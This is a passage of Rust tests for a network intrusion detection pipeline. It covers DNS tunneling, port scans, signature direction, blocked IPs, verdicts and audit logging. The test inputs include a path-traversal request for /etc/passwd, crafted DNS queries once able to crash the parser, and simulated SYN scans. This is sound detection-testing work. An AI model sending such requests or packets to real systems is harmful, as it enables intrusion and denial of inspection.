        payload.extend_from_slice(&[0, 1, 0, 1]); // QTYPE=A, QCLASS=IN

        let mut packet = Packet::new(0, src_ip, dst_ip, IpProtocol::Udp, "lo");
        if let Some(udp) = packet.udp_mut() {
            udp.src_port = 40000;
            udp.dst_port = 53;
            udp.payload = payload;
        }
        packet.raw_len = 200;
        packet
    }

    /// Regression: a DNS name longer than 100 bytes with a multi-byte character
    /// straddling byte 50 used to panic the worker (`&name[..50]` is not a char
    /// boundary). Release builds abort on panic and the queue rule fails open,
    /// so one crafted query stopped all inspection.
    #[tokio::test]
    async fn dns_long_name_with_multibyte_char_does_not_panic() {
        let mut pool = WorkerPool::default();
        let mut config = config_single_stage(PipelineStage::ProtocolAnalysis);
        config.enable_flows = true; // the protocol stage needs a flow

        // Label 1 (63 bytes): 49 x 'a', then U+00E9 (0xC3 0xA9) at bytes 49-50,
        // then 12 x 'a'. Label 2: 60 x 'b'. Name = 63 + 1 + 60 = 124 bytes.
        let mut label1 = vec![b'a'; 49];
        label1.extend_from_slice(&[0xC3, 0xA9]);
        label1.extend_from_slice(&[b'a'; 12]);
        let label2 = vec![b'b'; 60];

        let events = pool.process(make_dns_query(&[label1, label2]), &config).await;

        let tunneling: Vec<_> = events
            .iter()
            .filter(|e| e.message.contains("Possible DNS tunneling"))
            .collect();
        assert_eq!(tunneling.len(), 1, "long name should still be reported");
        assert!(tunneling[0].message.contains("(124 chars)"));
    }

    /// Invalid UTF-8 in a label becomes U+FFFD (3 bytes) in the parsed name, so
    /// the same boundary problem exists without any valid multi-byte input.
    #[tokio::test]
    async fn dns_long_name_with_invalid_utf8_does_not_panic() {
        let mut pool = WorkerPool::default();
        let mut config = config_single_stage(PipelineStage::ProtocolAnalysis);
        config.enable_flows = true;

        let label1 = vec![0xFFu8; 63];
        let label2 = vec![0xFFu8; 63];
        let events = pool.process(make_dns_query(&[label1, label2]), &config).await;
        assert!(events.iter().any(|e| e.message.contains("Possible DNS tunneling")));
    }

    /// Build a TCP packet with a payload.
    fn make_tcp_payload_packet(
        src: &str,
        dst: &str,
        src_port: u16,
        dst_port: u16,
        flags: TcpFlags,
        payload: &[u8],
    ) -> Packet {
        let mut packet = make_tcp_packet(src, dst, src_port, dst_port, flags);
        if let Some(tcp) = packet.tcp_mut() {
            tcp.payload = payload.to_vec();
        }
        packet.raw_len = 40 + payload.len() as u32;
        packet
    }

    /// Regression: the signature stage used to derive `to_server` from packet
    /// counts (`fwd_packets > bwd_packets`). On a flow where the server has sent
    /// more packets than the client, such as any download, a client packet was
    /// then treated as going to the client and `flow:to_server` rules missed.
    #[tokio::test]
    async fn signature_to_server_rule_matches_when_server_sent_more_packets() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("test.rules"),
            "alert tcp any any -> any any (msg:\"TEST client token\"; \
             flow:established,to_server; content:\"EVILTOKEN\"; sid:9900001; rev:1;)\n\
             alert tcp any any -> any any (msg:\"TEST server token\"; \
             flow:established,to_client; content:\"SRVTOKEN\"; sid:9900002; rev:1;)\n",
        )
        .unwrap();

        let mut pool = WorkerPool::new(WorkerConfig {
            rules_dir: Some(dir.path().to_path_buf()),
            ..Default::default()
        });
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = false;
        config.enable_layer234 = false;
        config.enable_flows = true;
        config.enable_signatures = true;

        let (client, server) = ("10.0.0.5", "192.168.1.10");
        let syn_ack = TcpFlags { syn: true, ack: true, fin: false, rst: false, psh: false, urg: false, ece: false, cwr: false };

        // Handshake.
        pool.process(make_tcp_packet(client, server, 40000, 8080, syn_flags()), &config).await;
        pool.process(make_tcp_packet(server, client, 8080, 40000, syn_ack), &config).await;
        pool.process(make_tcp_packet(client, server, 40000, 8080, ack_flags()), &config).await;

        // The server sends more packets than the client has (a download).
        for _ in 0..6 {
            let pkt = make_tcp_payload_packet(server, client, 8080, 40000, ack_psh_flags(), b"benign response data");
            let events = pool.process(pkt, &config).await;
            assert!(events.is_empty(), "benign server data should not match: {:?}", events);
        }

        // Client packet carrying the token: the to_server rule must fire.
        let pkt = make_tcp_payload_packet(client, server, 40000, 8080, ack_psh_flags(), b"xx EVILTOKEN xx");
        let events = pool.process(pkt, &config).await;
        assert!(
            events.iter().any(|e| e.message.contains("TEST client token")),
            "to_server rule missed a client packet on a server-heavy flow: {:?}",
            events
        );

        // And direction still gates: the same token from the server must not
        // fire the to_server rule, while the to_client rule fires on its own token.
        let pkt = make_tcp_payload_packet(server, client, 8080, 40000, ack_psh_flags(), b"xx EVILTOKEN xx");
        let events = pool.process(pkt, &config).await;
        assert!(
            !events.iter().any(|e| e.message.contains("TEST client token")),
            "to_server rule fired on a server packet: {:?}",
            events
        );

        let pkt = make_tcp_payload_packet(server, client, 8080, 40000, ack_psh_flags(), b"xx SRVTOKEN xx");
        let events = pool.process(pkt, &config).await;
        assert!(
            events.iter().any(|e| e.message.contains("TEST server token")),
            "to_client rule missed a server packet: {:?}",
            events
        );
    }

    /// Regression: a scan that stops was never reported. The scan detector
    /// judges a source's window only when a later packet from that source
    /// crosses the window boundary, and nothing closed windows on a timer, so a
    /// source that sent a burst and went quiet left its window open forever
    /// (and its packets held in memory).
    #[tokio::test]
    async fn stopped_scan_is_reported_by_the_window_sweep() {
        let mut pool = WorkerPool::default();
        let config = config_single_stage(PipelineStage::Layer234Detect);
        let scanner: std::net::IpAddr = "203.0.113.9".parse().unwrap();

        // One burst: SYNs to 300 ports, then silence.
        let mut last_ts = 0u64;
        let mut inline_scan_events = 0;
        for port in 1..=300u16 {
            let packet = make_tcp_packet("203.0.113.9", "192.168.1.10", 40000, port, syn_flags());
            last_ts = packet.timestamp_ns();
            let events = pool.process(packet, &config).await;
            inline_scan_events += events
                .iter()
                .filter(|e| matches!(e.event_type, DetectionType::PortScan))
                .count();
        }
        assert_eq!(inline_scan_events, 0, "the window is still open, nothing to report yet");
        assert_eq!(pool.layer234_open_windows(), 1);

        // Before the window has aged out, a sweep leaves it alone.
        assert!(pool.sweep_layer234(last_ts + 1_000_000_000).await.is_empty());
        assert_eq!(pool.layer234_open_windows(), 1);

        // 11 seconds on (the window is 10 s), with no further packet from the
        // scanner, the sweep closes the window and reports the scan.
        let swept = pool.sweep_layer234(last_ts + 11_000_000_000).await;
        let scan_events: Vec<_> = swept
            .iter()
            .flat_map(|(events, _)| events.iter())
            .filter(|e| matches!(e.event_type, DetectionType::PortScan) && e.src_ip == scanner)
            .collect();
        assert!(!scan_events.is_empty(), "stopped scan was not reported: {:?}", swept);

        // Each group is one source, and carries the analyzer's decision.
        for (events, _blocking) in &swept {
            assert!(!events.is_empty());
            assert!(events.iter().all(|e| e.src_ip == events[0].src_ip));
        }

        // The window is gone: memory is released and nothing is reported twice.
        assert_eq!(pool.layer234_open_windows(), 0);
        assert!(pool.sweep_layer234(last_ts + 30_000_000_000).await.is_empty());
    }

    /// The sweep must not disturb a source that is still inside its window.
    #[tokio::test]
    async fn window_sweep_leaves_quiet_benign_sources_unreported() {
        let mut pool = WorkerPool::default();
        let config = config_single_stage(PipelineStage::Layer234Detect);

        // A few packets of one ordinary connection.
        let mut last_ts = 0u64;
        for flags in [syn_flags(), ack_flags(), ack_psh_flags(), ack_flags()] {
            let packet = make_tcp_packet("10.0.0.5", "192.168.1.10", 40000, 443, flags);
            last_ts = packet.timestamp_ns();
            pool.process(packet, &config).await;
        }

        let swept = pool.sweep_layer234(last_ts + 11_000_000_000).await;
        assert!(swept.is_empty(), "benign source reported: {:?}", swept);
        assert_eq!(pool.layer234_open_windows(), 0, "its window is still released");
    }

    fn make_udp_payload_packet(src: &str, dst: &str, src_port: u16, dst_port: u16, payload: &[u8]) -> Packet {
        let mut packet = Packet::new(0, src.parse().unwrap(), dst.parse().unwrap(), IpProtocol::Udp, "lo");
        if let Some(udp) = packet.udp_mut() {
            udp.src_port = src_port;
            udp.dst_port = dst_port;
            udp.payload = payload.to_vec();
        }
        packet.raw_len = 28 + payload.len() as u32;
        packet
    }

    /// Regression: `flow:established` could never match on UDP. The signature
    /// stage called a flow established only in TCP state `Established`.
    ///
    /// For UDP it now means traffic has been seen in both directions. A single
    /// one-way datagram does not count: that is the property that keeps a
    /// spoofed packet from matching an `established` rule.
    #[tokio::test]
    async fn udp_flow_established_rule_matches_once_both_directions_are_seen() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("test.rules"),
            "alert udp any any -> any any (msg:\"TEST udp established\"; \
             flow:established; content:\"UDPTOKEN\"; sid:9900003; rev:1;)\n\
             alert udp any any -> any any (msg:\"TEST udp any state\"; \
             content:\"UDPTOKEN\"; sid:9900004; rev:1;)\n",
        )
        .unwrap();

        let mut pool = WorkerPool::new(WorkerConfig {
            rules_dir: Some(dir.path().to_path_buf()),
            ..Default::default()
        });
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = false;
        config.enable_layer234 = false;
        config.enable_flows = true;
        config.enable_signatures = true;

        let (client, server) = ("10.0.0.5", "192.168.1.10");
        let fired = |events: &[DetectionEvent], msg: &str| events.iter().any(|e| e.message.contains(msg));

        // First datagram, one way only: not established. The rule without the
        // flow option shows the content itself does match.
        let pkt = make_udp_payload_packet(client, server, 40000, 5000, b"xx UDPTOKEN xx");
        let events = pool.process(pkt, &config).await;
        assert!(fired(&events, "TEST udp any state"), "{:?}", events);
        assert!(
            !fired(&events, "TEST udp established"),
            "a one-way datagram matched an established rule: {:?}",
            events
        );

        // The server answers.
        let pkt = make_udp_payload_packet(server, client, 5000, 40000, b"reply");
        pool.process(pkt, &config).await;

        // Both directions seen: the established rule fires now.
        let pkt = make_udp_payload_packet(client, server, 40000, 5000, b"xx UDPTOKEN xx");
        let events = pool.process(pkt, &config).await;
        assert!(
            fired(&events, "TEST udp established"),
            "established rule missed on a two-way UDP flow: {:?}",
            events
        );
    }

    /// Test 1: Flow Tracker stage
    /// Verifies that flow tracking updates flow state (no events, but metrics update)
    #[tokio::test]
    async fn test_stage1_flow_tracker() {
        let mut pool = WorkerPool::default();
        let config = config_single_stage(PipelineStage::FlowTracker);

        // SYN packet to start a flow
        let syn_flags = syn_flags();
        let packet = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678, 80, syn_flags);

        let _events = pool.process(packet, &config).await;

        // Flow tracker doesn't generate events directly, but processes packets
        assert_eq!(pool.packets_processed(), 1);

        // Check stage metrics were updated
        if let Some(metrics) = pool.stage_metrics().get(PipelineStage::FlowTracker) {
            let snap = metrics.snapshot();
            assert!(snap.pass_count >= 1, "FlowTracker pass_count should be >= 1");
        }

        // Flow tracking verified via stage metrics pass_count above
    }

    /// Test 2: Layer234Detect stage (v4 spec - replaces scan/dos/brute force)
    /// Tests the unified layer234 stage processes packets
    #[tokio::test]
    async fn test_stage2_layer234() {
        let mut pool = WorkerPool::default();
        let config = config_single_stage(PipelineStage::Layer234Detect);

        let syn_flags = syn_flags();

        // Send SYN packets to many different ports (scan behavior)
        for port in 1..50 {
            let packet = make_tcp_packet("10.0.0.75", "192.168.1.1", 45678, port, syn_flags.clone());
            let _events = pool.process(packet, &config).await;
        }

        // Check stage metrics
        if let Some(metrics) = pool.stage_metrics().get(PipelineStage::Layer234Detect) {
            let snap = metrics.snapshot();
            assert!(snap.pass_count >= 40, "Layer234Detect should process packets");
            println!("Layer234Detect: pass={}, marked={}", snap.pass_count, snap.marked_count);
        }

        // Verify packets were processed through the pipeline
        assert_eq!(pool.packets_processed(), 49);
    }

    /// Test 3: Signature Matching stage
    /// Tests that signature matching stage processes packets without errors
    /// Note: By default no rules are loaded, so no matches will occur
    #[tokio::test]
    async fn test_stage3_signature_matching() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_signatures = true;

        // Packet to SSH port - stage should process without error
        let syn_flags = syn_flags();
        let packet = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678, 22, syn_flags);

        let _events = pool.process(packet, &config).await;

        // Check stage metrics - without loaded rules, no matches expected
        if let Some(metrics) = pool.stage_metrics().get(PipelineStage::SignatureMatching) {
            let snap = metrics.snapshot();
            assert!(snap.pass_count >= 1, "SignatureMatching should process packet");
            println!("SignatureMatching: pass={}, marked={}", snap.pass_count, snap.marked_count);
        }

        // Note: Without loaded rules, no signature match events are expected
        assert_eq!(pool.packets_processed(), 1);
    }

    /// Test 0: IP Filter stage
    /// Adds blocked IP and verifies detection
    #[tokio::test]
    async fn test_stage0_ipfilter() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = true;
        config.enable_correlation = true;

        // Add a known blocked IP to the filter
        let malicious_ip: IpAddr = "198.51.100.1".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .block(malicious_ip, "Known C2 server".to_string());

        // Send packet FROM the blocked IP
        let syn_flags = syn_flags();
        let packet = make_tcp_packet("198.51.100.1", "192.168.1.1", 45678, 80, syn_flags);

        let events = pool.process(packet, &config).await;

        // Check stage metrics
        if let Some(metrics) = pool.stage_metrics().get(PipelineStage::IpFilter) {
            let snap = metrics.snapshot();
            assert!(snap.pass_count >= 1, "IpFilter should process packet");
            assert!(snap.marked_count >= 1, "Blocked IP should be marked");
            println!("IpFilter: pass={}, marked={}", snap.pass_count, snap.marked_count);
        }

        // Check for malicious IP detection event
        let has_malicious_ip = events.iter().any(|e| matches!(e.event_type, DetectionType::MaliciousIp));
        assert!(has_malicious_ip, "Should detect malicious IP for blocked source");
    }

    /// Test 5: Protocol Analysis stage
    /// Sends HTTP request with path traversal to trigger protocol anomaly
    #[tokio::test]
    async fn test_stage5_protocol_analysis() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_flows = true; // Need flow for protocol analysis
        config.enable_protocols = true;
        config.enable_correlation = true;

        // First, establish a flow
        let syn_flags = syn_flags();
        let syn_pkt = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678, 80, syn_flags);
        let _ = pool.process(syn_pkt, &config).await;

        // Now send HTTP request with path traversal
        let ack_flags = ack_psh_flags();
        let mut http_packet = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678, 80, ack_flags);
        if let Some(tcp) = http_packet.tcp_mut() {
            tcp.payload = b"GET /../../etc/passwd HTTP/1.1\r\nHost: target\r\n\r\n".to_vec();
        }

        let events = pool.process(http_packet, &config).await;

        // Check stage metrics
        if let Some(metrics) = pool.stage_metrics().get(PipelineStage::ProtocolAnalysis) {
            let snap = metrics.snapshot();
            assert!(snap.pass_count >= 1, "ProtocolAnalysis should process packet");
            println!("ProtocolAnalysis: pass={}, marked={}", snap.pass_count, snap.marked_count);
        }

        // Protocol analysis generates events for suspicious HTTP requests
        println!("Protocol analysis events: {}", events.len());
        for event in &events {
            println!("  Event: {:?} - {}", event.event_type, event.message);
        }
    }

    /// Test 6: ML Anomaly Detection stage
    /// Creates a flow with anomalous characteristics
    #[tokio::test]
    async fn test_stage6_ml_detection() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_flows = true; // Need flow for ML
        config.enable_ml = true;
        config.enable_correlation = true;

        // ML requires flows to be established. Create multiple packets to build a flow
        let syn_flags = syn_flags();
        let ack_flags = ack_flags();

        // Send packets to establish flow
        let syn = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678, 80, syn_flags);
        let _ = pool.process(syn, &config).await;

        // Add data packets
        for _ in 0..5 {
            let mut data_pkt = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678, 80, ack_flags.clone());
            if let Some(tcp) = data_pkt.tcp_mut() {
                tcp.payload = vec![0xAB; 1000]; // 1KB payload
            }
            let _ = pool.process(data_pkt, &config).await;
        }

        // Check stage metrics
        if let Some(metrics) = pool.stage_metrics().get(PipelineStage::MLDetection) {
            let snap = metrics.snapshot();
            println!("MLDetection: pass={}, marked={}", snap.pass_count, snap.marked_count);
            // ML stage processes flows, so it should have some passes
            assert!(snap.pass_count >= 1, "MLDetection should process flows");
        }

        // Note: ML detection requires training phase to complete before it generates alerts
        // In a real test, we'd need to put the ML engine in Detecting state
        println!("ML stage processed (detection requires trained model)");
    }

    /// Test 7: Correlation stage
    /// Verifies that events from IP filter are passed to correlation
    #[tokio::test]
    async fn test_stage7_correlation() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        // Enable IP filter + correlation to test event correlation
        // Note: Use "watch" not "block" because blocked IPs stop processing
        config.enable_ipfilter = true;
        config.enable_correlation = true;

        // Add watched IP to the filter (watch allows packet to continue through pipeline)
        let suspicious_ip: IpAddr = "10.0.0.1".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .watch(suspicious_ip, "Suspicious activity".to_string());

        // Send packets from watched IP
        let syn_flags = syn_flags();

        let mut all_events = Vec::new();
        for i in 0..5 {
            let packet = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678 + i, 22, syn_flags.clone());
            let events = pool.process(packet, &config).await;
            all_events.extend(events);
        }

        // Check correlation stage metrics
        if let Some(metrics) = pool.stage_metrics().get(PipelineStage::Correlation) {
            let snap = metrics.snapshot();
            println!("Correlation: pass={}, marked={}", snap.pass_count, snap.marked_count);
            assert!(snap.pass_count >= 1, "Correlation should process events");
        }

        // Events should be generated from IP filter (ThreatIntelMatch for watched IPs)
        println!("Total events after correlation: {}", all_events.len());
        for event in &all_events {
            println!("  Event: {:?} - {}", event.event_type, event.message);
        }

        // We should have events from IP filter
        assert!(!all_events.is_empty(), "Should have events from IP filter");
    }

    /// Integration test: All stages work together
    #[tokio::test]
    async fn test_all_stages_integration() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        // Enable stages we need for testing
        config.enable_ipfilter = true;

        // Add blocked IP for IP filter
        let blocked_ip: IpAddr = "203.0.113.1".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .block(blocked_ip, "Known botnet".to_string());

        // Test 1: Normal traffic (should pass through without alerts)
        let syn_flags = syn_flags();
        let normal_pkt = make_tcp_packet("10.0.0.1", "192.168.1.1", 45678, 80, syn_flags.clone());
        let events = pool.process(normal_pkt, &config).await;
        println!("Normal packet events: {}", events.len());
        assert!(events.is_empty(), "Normal traffic should not trigger events");

        // Test 2: Blocked IP match (malicious source IP)
        let malicious_pkt = make_tcp_packet("203.0.113.1", "192.168.1.1", 45678, 80, syn_flags.clone());
        let events = pool.process(malicious_pkt, &config).await;
        println!("Blocked IP events: {}", events.len());
        assert!(events.iter().any(|e| matches!(e.event_type, DetectionType::MaliciousIp)),
            "Should detect blocked IP");

        // Print final stage metrics
        println!("\n=== Stage Metrics Summary ===");
        for stage in PipelineStage::all() {
            if let Some(metrics) = pool.stage_metrics().get(stage) {
                let snap = metrics.snapshot();
                println!("{:25} | pass: {:>5} | marked: {:>5} | time: {:>8}ns",
                    stage.name(), snap.pass_count, snap.marked_count, snap.processing_time_ns);
            }
        }

        // Verify multiple packets were processed through the pipeline
        assert_eq!(pool.packets_processed(), 2);
    }

    // ========================================================================
    // Verdict Pipeline Tests
    // ========================================================================

    /// Test that process_full returns PacketAnalysis with verdict
    #[tokio::test]
    async fn test_process_full_returns_analysis() {
        let mut pool = WorkerPool::default();
        let config = PipelineConfig::default();

        let packet = make_packet();
        let analysis = pool.process_full(packet, &config).await;

        // Normal packet should have Accept verdict
        assert_eq!(analysis.verdict(), crate::core::PacketVerdict::Accept);
        assert_eq!(analysis.suggested_verdict(), crate::core::PacketVerdict::Accept);
        assert!(!analysis.should_drop());
    }

    /// Test that blocked IP triggers verdict change
    #[tokio::test]
    async fn test_blocked_ip_verdict() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = true;

        // Block an IP address
        let blocked_ip: IpAddr = "198.51.100.50".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .block(blocked_ip, "Test blocked IP".to_string());

        // Send packet from blocked IP
        let syn_flags = syn_flags();
        let packet = make_tcp_packet("198.51.100.50", "192.168.1.1", 45678, 80, syn_flags);
        let analysis = pool.process_full(packet, &config).await;

        // Should have events from IP filter
        assert!(analysis.event_count() > 0, "Should have detection events");

        // Verdict should reflect blocking (High severity = BlockAfterThreshold)
        // First packet won't block immediately due to threshold policy
        println!("Verdict: {:?}, Suggested: {:?}", analysis.verdict(), analysis.suggested_verdict());

        // suggested_verdict should indicate Drop was suggested
        assert_eq!(analysis.suggested_verdict(), crate::core::PacketVerdict::Drop);
    }

    /// Test that would_block() correctly identifies suppressed blocking
    #[tokio::test]
    async fn test_would_block_indicator() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = true;

        // Block an IP (High severity = BlockAfterThreshold, needs 5 events)
        let blocked_ip: IpAddr = "198.51.100.60".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .block(blocked_ip, "Test threshold IP".to_string());

        let syn_flags = syn_flags();

        // First 4 packets should have would_block() = true (suggested Drop, actual Accept)
        for i in 0..4 {
            let packet = make_tcp_packet("198.51.100.60", "192.168.1.1", 45678 + i, 80, syn_flags.clone());
            let analysis = pool.process_full(packet, &config).await;

            // High severity + first few packets = threshold not reached
            // suggested_verdict = Drop, actual verdict = Accept
            assert!(analysis.would_block(), "Packet {} should indicate would_block", i);
            assert_eq!(analysis.verdict(), crate::core::PacketVerdict::Accept);
        }

        // 5th packet should actually block (threshold reached)
        let packet = make_tcp_packet("198.51.100.60", "192.168.1.1", 45682, 80, syn_flags);
        let analysis = pool.process_full(packet, &config).await;

        // Now should actually block
        assert!(analysis.should_drop(), "5th packet should be blocked");
        assert_eq!(analysis.verdict(), crate::core::PacketVerdict::Drop);
        assert!(!analysis.would_block(), "should_drop means not would_block");
    }

    /// Test verdict propagation from stage through AlertAnalyzer
    #[tokio::test]
    async fn test_verdict_propagation() {
        use crate::core::PacketVerdict;

        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = true;

        // Watch an IP (Low severity = AlertOnly, never blocks)
        let watched_ip: IpAddr = "198.51.100.70".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .watch(watched_ip, "Test watched IP".to_string());

        let syn_flags = syn_flags();
        let packet = make_tcp_packet("198.51.100.70", "192.168.1.1", 45678, 80, syn_flags);
        let analysis = pool.process_full(packet, &config).await;

        // Watched IP generates ThreatIntelMatch event with Low severity
        // Low severity policy = AlertOnly, so verdict should be Accept
        assert_eq!(analysis.verdict(), PacketVerdict::Accept);

        // Events should be generated for visibility
        assert!(analysis.event_count() > 0 || analysis.events.len() > 0,
            "Should have events for watched IP");
    }

    /// Full pipeline integration test with timing, detection, and audit logging
    #[tokio::test]
    async fn test_full_pipeline_with_timing_detection_audit() {
        use crate::audit::{AuditLogger, AuditConfig, AuditFormat, StageTimer, StageResult};
        use crate::core::PacketVerdict;
        use std::time::{Duration, Instant};
        use tempfile::TempDir;

        // Setup audit logger
        let temp_dir = TempDir::new().unwrap();
        let audit_path = temp_dir.path().join("test_audit.jsonl");

        let audit_config = AuditConfig {
            enabled: true,
            format: AuditFormat::JsonLines,
            output_path: audit_path.clone(),
            buffer_size: 1, // Flush immediately for test
            ..Default::default()
        };
        let audit_logger = AuditLogger::new(audit_config).unwrap();

        // Setup worker pool with all stages
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = true;
        config.enable_flows = true;
        config.enable_layer234 = true;
        config.enable_signatures = true;
        config.enable_protocols = true;
        config.enable_ml = true;
        config.enable_correlation = true;

        // Block an IP for testing detection
        let blocked_ip: IpAddr = "198.51.100.99".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .block(blocked_ip, "Test blocked for audit".to_string());

        println!("\n=== Full Pipeline Integration Test ===\n");

        // Test 1: Normal traffic (should pass through)
        println!("Test 1: Normal traffic");
        let total_start = Instant::now();
        let mut stage_results: Vec<StageResult> = Vec::new();

        let packet = make_tcp_packet("192.168.1.100", "10.0.0.1", 45000, 443, ack_psh_flags());

        // Time individual conceptual stages (simulated)
        let timer = StageTimer::start("ipfilter", 0);
        let analysis = pool.process_full(packet.clone(), &config).await;
        let result = timer.finish(&analysis);
        stage_results.push(result);

        let total_time = total_start.elapsed();

        println!("  Verdict: {:?}", analysis.verdict());
        println!("  Events: {}", analysis.events.len());
        println!("  Total time: {:?}", total_time);
        assert_eq!(analysis.verdict(), PacketVerdict::Accept);

        // Create audit record
        let audit_record = audit_logger.create_record(&analysis, stage_results.clone(), total_time);
        audit_logger.log(audit_record);

        // Test 2: Blocked IP traffic
        println!("\nTest 2: Blocked IP traffic");
        let total_start = Instant::now();
        stage_results.clear();

        let packet = make_tcp_packet("198.51.100.99", "10.0.0.1", 45001, 80, syn_flags());

        let timer = StageTimer::start("full_pipeline", 0);
        let analysis = pool.process_full(packet, &config).await;
        let result = timer.finish(&analysis);
        stage_results.push(result);

        let total_time = total_start.elapsed();

        println!("  Verdict: {:?}", analysis.verdict());
        println!("  Suggested: {:?}", analysis.suggested_verdict());
        println!("  Would block: {}", analysis.would_block());
        println!("  Events: {}", analysis.events.len());
        println!("  Total time: {:?}", total_time);

        // Should detect and suggest blocking
        assert!(analysis.events.len() > 0, "Should detect blocked IP");
        assert_eq!(analysis.suggested_verdict(), PacketVerdict::Drop);

        // Create audit record
        let audit_record = audit_logger.create_record(&analysis, stage_results.clone(), total_time);
        assert!(audit_record.would_block || audit_record.actual_verdict == "Drop");
        audit_logger.log(audit_record);

        // Test 3: Multiple packets to trigger threshold blocking
        println!("\nTest 3: Threshold blocking (5 packets)");
        for i in 0..5 {
            let packet = make_tcp_packet("198.51.100.99", "10.0.0.1", 45002 + i, 22, syn_flags());
            let analysis = pool.process_full(packet, &config).await;

            let audit_record = audit_logger.create_record(&analysis, vec![], Duration::from_micros(100));
            audit_logger.log(audit_record);

            println!("  Packet {}: verdict={:?}, would_block={}", i+1, analysis.verdict(), analysis.would_block());
        }

        // Test 4: Port scan simulation
        println!("\nTest 4: Port scan simulation (rapid SYN to multiple ports)");
        let scan_start = Instant::now();
        let scanner_ip = "198.51.100.88";
        let target_ip = "10.0.0.50";

        for port in [22, 23, 25, 80, 443, 8080, 8443, 3306, 5432, 6379] {
            let packet = make_tcp_packet(scanner_ip, target_ip, 50000, port, syn_flags());
            let analysis = pool.process_full(packet, &config).await;

            if analysis.events.len() > 0 {
                println!("  Port {}: {} events detected", port, analysis.events.len());
                for event in &analysis.events {
                    println!("    - {:?}: {} (severity: {:?})", event.event_type, event.message, event.severity);
                }
            }

            let audit_record = audit_logger.create_record(&analysis, vec![], scan_start.elapsed());
            audit_logger.log(audit_record);
        }

        // Flush and verify audit file
        audit_logger.flush();

        let audit_content = std::fs::read_to_string(&audit_path).unwrap();
        let lines: Vec<&str> = audit_content.lines().collect();
        println!("\n=== Audit Log Summary ===");
        println!("  Total records: {}", lines.len());

        // Parse a few records to verify structure
        for (i, line) in lines.iter().take(3).enumerate() {
            let record: serde_json::Value = serde_json::from_str(line).unwrap();
            println!("\n  Record {}:", i + 1);
            println!("    src_ip: {}", record["src_ip"]);
            println!("    dst_ip: {}", record["dst_ip"]);
            println!("    protocol: {}", record["protocol"]);
            println!("    suggested_verdict: {}", record["suggested_verdict"]);
            println!("    actual_verdict: {}", record["actual_verdict"]);
            println!("    would_block: {}", record["would_block"]);
            println!("    events: {}", record["events"].as_array().map(|a| a.len()).unwrap_or(0));
            println!("    processing_time_us: {}", record["processing_time_us"]);
        }

        // Assertions
        assert!(lines.len() >= 15, "Should have at least 15 audit records");

        // Verify JSON structure is valid
        for line in &lines {
            let _: serde_json::Value = serde_json::from_str(line)
                .expect("Each line should be valid JSON");
        }

        // Check that blocked IP records have correct would_block
        let blocked_records: Vec<serde_json::Value> = lines.iter()
            .filter_map(|l| serde_json::from_str(l).ok())
            .filter(|r: &serde_json::Value| r["src_ip"].as_str() == Some("198.51.100.99"))
            .collect();

        assert!(blocked_records.len() >= 5, "Should have records for blocked IP");

        println!("\n=== Test Complete ===");
        println!("All assertions passed!");
    }

    /// Test audit logger with different severity policies
    #[tokio::test]
    async fn test_audit_severity_filtering() {
        use crate::audit::{AuditLogger, AuditConfig, AuditFormat};
        use crate::core::{DetectionType, Severity, DetectionEvent};
        use tempfile::TempDir;

        let temp_dir = TempDir::new().unwrap();

        // Test with min_severity = High (should filter out lower severity)
        let audit_path = temp_dir.path().join("high_severity.jsonl");
        let audit_config = AuditConfig {
            enabled: true,
            format: AuditFormat::JsonLines,
            output_path: audit_path.clone(),
            buffer_size: 1,
            min_severity: Severity::High,
            only_with_events: true,
            ..Default::default()
        };
        let audit_logger = AuditLogger::new(audit_config).unwrap();

        let mut pool = WorkerPool::default();
        let config = PipelineConfig::default();

        // Normal packet (no events, should be filtered)
        let packet = make_tcp_packet("192.168.1.1", "10.0.0.1", 45000, 80, ack_flags());
        let analysis = pool.process_full(packet, &config).await;
        let record = audit_logger.create_record(&analysis, vec![], std::time::Duration::from_micros(50));
        audit_logger.log(record);

        audit_logger.flush();

        let content = std::fs::read_to_string(&audit_path).unwrap();
        assert!(content.is_empty(), "Should filter packets without events when only_with_events=true");

        println!("Severity filtering test passed!");
    }

    /// Test per-stage timing metrics for ALL 8 pipeline stages
    #[tokio::test]
    async fn test_stage_timing_metrics() {
        use crate::audit::StageResult;
        use std::time::Instant;

        println!("\n=== All 8 Pipeline Stages Timing Test ===\n");

        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();

        // Enable all stages
        config.enable_ipfilter = true;
        config.enable_flows = true;
        config.enable_layer234 = true;
        config.enable_signatures = true;
        config.enable_protocols = true;
        config.enable_wasm = true;
        config.enable_ml = true;
        config.enable_correlation = true;

